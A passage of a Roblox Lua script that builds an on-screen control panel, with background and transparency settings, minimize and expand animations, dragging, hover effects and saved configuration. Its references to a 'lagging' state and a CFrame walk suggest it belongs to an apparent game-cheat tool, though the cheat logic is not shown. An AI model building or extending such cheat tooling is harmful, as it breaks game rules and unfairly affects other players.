            btn.BackgroundTransparency = 0.15
        end
    end
end

for i, id in ipairs(BG_IDS) do
    local b = Instance.new("TextButton")
    b.Position = UDim2.fromOffset(10, 30 + (i - 1) * 24)
    b.Size = UDim2.new(1, -20, 0, 20)
    b.BackgroundColor3 = C.input
    b.BackgroundTransparency = 0.15
    b.Text = "ID " .. tostring(i) .. "  •  " .. tostring(id)
    b.TextColor3 = C.gray
    b.TextSize = 10
    b.Font = Enum.Font.GothamBold
    b.AutoButtonColor = false
    b.ZIndex = 22
    b.Parent = settingsPanel
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
    local st = Instance.new("UIStroke", b)
    st.Color = C.accent
    st.Thickness = 1
    st.Transparency = 0.4

    b.MouseButton1Click:Connect(function()
        bounce(b)
        config.BgId = id
        applyBg()
        refreshBgButtons()
        saveConfig()
    end)
    table.insert(bgButtons, b)
end

local bgTransLabel = Instance.new("TextLabel")
bgTransLabel.BackgroundTransparency = 1
bgTransLabel.Position = UDim2.fromOffset(10, 30 + #BG_IDS * 24 + 4)
bgTransLabel.Size = UDim2.fromOffset(80, 16)
bgTransLabel.Font = Enum.Font.GothamBold
bgTransLabel.Text = "Transparencia"
bgTransLabel.TextColor3 = C.gray
bgTransLabel.TextSize = 10
bgTransLabel.TextXAlignment = Enum.TextXAlignment.Left
bgTransLabel.ZIndex = 21
bgTransLabel.Parent = settingsPanel

local bgTransBox = Instance.new("TextBox")
bgTransBox.AnchorPoint = Vector2.new(1, 0)
bgTransBox.Position = UDim2.new(1, -10, 0, 30 + #BG_IDS * 24 + 2)
bgTransBox.Size = UDim2.fromOffset(50, 18)
bgTransBox.BackgroundColor3 = C.input
bgTransBox.BackgroundTransparency = 0.15
bgTransBox.Text = tostring(config.BgTransparency)
bgTransBox.TextColor3 = C.white
bgTransBox.TextSize = 11
bgTransBox.Font = Enum.Font.GothamBold
bgTransBox.ClearTextOnFocus = false
bgTransBox.ZIndex = 22
bgTransBox.Parent = settingsPanel
Instance.new("UICorner", bgTransBox).CornerRadius = UDim.new(0, 6)
local bgTransSt = Instance.new("UIStroke", bgTransBox)
bgTransSt.Color = C.accent
bgTransSt.Thickness = 1
bgTransSt.Transparency = 0.4

bgTransBox.FocusLost:Connect(function()
    local v = tonumber(bgTransBox.Text)
    if v then
        config.BgTransparency = math.clamp(v, 0, 1)
    end
    bgTransBox.Text = tostring(config.BgTransparency)
    applyBg()
    saveConfig()
end)

local SP_H = 30 + #BG_IDS * 24 + 30

local function openSettings()
    settingsOpen = true
    settingsPanel.Visible = true
    settingsPanel.Size = UDim2.fromOffset(GUI_W - 20, 0)
    refreshBgButtons()
    tween(settingsPanel, 0.22, {Size = UDim2.fromOffset(GUI_W - 20, SP_H)}, Enum.EasingStyle.Quint):Play()
end

local function closeSettings()
    settingsOpen = false
    local tw = tween(settingsPanel, 0.18, {Size = UDim2.fromOffset(GUI_W - 20, 0)}, Enum.EasingStyle.Quint)
    tw:Play()
    tw.Completed:Connect(function()
        if not settingsOpen then settingsPanel.Visible = false end
    end)
end

settingsBtn.MouseButton1Click:Connect(function()
    bounce(settingsBtn, 0.85)
    if settingsOpen then closeSettings() else openSettings() end
end)

spClose.MouseButton1Click:Connect(function()
    bounce(spClose, 0.85)
    closeSettings()
end)

-- ============ MINIMIZE / EXPAND ============
local function applyMinimized()
    if isAnimating then return end
    isAnimating = true

    if settingsOpen then closeSettings() end

    local targetH = config.Minimized and MINI_H or GUI_H

    local tw = tween(main, 0.32, {
        Size = UDim2.fromOffset(GUI_W, targetH)
    }, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

    tw:Play()

    if config.Minimized then
        expanded.Visible = false
        miniBar.Visible = true
        minBtn.Text = "+"
    else
        miniBar.Visible = false
        expanded.Visible = true
        for _, child in ipairs(expanded:GetChildren()) do
            if child:IsA("Frame") or child:IsA("TextButton") then
                local orig = child.BackgroundTransparency
                child.BackgroundTransparency = 1
                tween(child, 0.28, {BackgroundTransparency = orig}, Enum.EasingStyle.Quad):Play()
            end
        end
        minBtn.Text = "-"
    end

    tw.Completed:Connect(function()
        isAnimating = false
    end)
end

minBtn.MouseButton1Click:Connect(function()
    if isAnimating then return end
    bounce(minBtn)
    config.Minimized = not config.Minimized
    applyMinimized()
    saveConfig()
end)

-- Drag
local dragging, dragStart, startPos, touchIndex = false
local function clampPos(pos)
    local cam = workspace.CurrentCamera
    local vs = cam and cam.ViewportSize or Vector2.new(1920, 1080)
    local inset = GuiService:GetGuiInset()
    local x = math.clamp(pos.X.Offset + pos.X.Scale * vs.X, 0, math.max(0, vs.X - main.AbsoluteSize.X))
    local y = math.clamp(pos.Y.Offset + pos.Y.Scale * (vs.Y - inset.Y), 0, math.max(0, vs.Y - inset.Y - main.AbsoluteSize.Y))
    return UDim2.fromOffset(x, y)
end

main.InputBegan:Connect(function(input)
    if config.MainLocked or isAnimating then return end
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = main.Position
        touchIndex = input.UserInputType == Enum.UserInputType.Touch and input.UserInputIndex or nil
    end
end)

UserInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    local isTouch = input.UserInputType == Enum.UserInputType.Touch
    if isTouch or input.UserInputType == Enum.UserInputType.MouseMovement then
        if isTouch and touchIndex and input.UserInputIndex ~= touchIndex then return end
        local delta = input.Position - dragStart
        main.Position = clampPos(UDim2.new(
            startPos.X.Scale, startPos.X.Offset + delta.X,
            startPos.Y.Scale, startPos.Y.Offset + delta.Y
        ))
    end
end)

UserInputService.InputEnded:Connect(function(input)
    if not dragging then return end
    local isTouch = input.UserInputType == Enum.UserInputType.Touch
    if isTouch or input.UserInputType == Enum.UserInputType.MouseButton1 then
        if isTouch and touchIndex and input.UserInputIndex ~= touchIndex then return end
        dragging = false
        touchIndex = nil
        config.MainX = main.Position.X.Offset
        config.MainY = main.Position.Y.Offset
        saveConfig()
    end
end)

-- Hover
local function addHover(btn, normalColor, hoverColor)
    btn.MouseEnter:Connect(function()
        if not lagging or (btn ~= startBtn and btn ~= miniStartBtn) then
            tween(btn, 0.14, {BackgroundColor3 = hoverColor}):Play()
        end
    end)
    btn.MouseLeave:Connect(function()
        if not lagging or (btn ~= startBtn and btn ~= miniStartBtn) then
            tween(btn, 0.14, {BackgroundColor3 = normalColor}):Play()
        elseif lagging and (btn == startBtn or btn == miniStartBtn) then
            tween(btn, 0.14, {BackgroundColor3 = C.green}):Play()
        end
    end)
end

addHover(startBtn, C.accent, Color3.fromRGB(255, 60, 70))
addHover(miniStartBtn, C.accent, Color3.fromRGB(255, 60, 70))

-- Character reset
LocalPlayer.CharacterAdded:Connect(function()
    lastWalkTime = 0
    lastBrainrot = nil
    lastRoundCheck = 0
    if cframeConn then pcall(function() cframeConn:Disconnect() end); cframeConn = nil end
    task.wait(0.2)
    if config.CFrameEnabled and lagging then startCFrameWalk() end
end)

-- Init
if config.Minimized then
    expanded.Visible = false
    miniBar.Visible = true
    minBtn.Text = "+"
else
    expanded.Visible = true
    miniBar.Visible = false
    minBtn.Text = "-"
end
paintWalk()
paintIdle()
paintLock()

-- Entrada suave
main.BackgroundTransparency = 1
mainStroke.Transparency = 1
tween(main, 0.4, {BackgroundTransparency = 0.35}):Play()
tween(mainStroke, 0.5, {Transparency = 0.25}):Play()
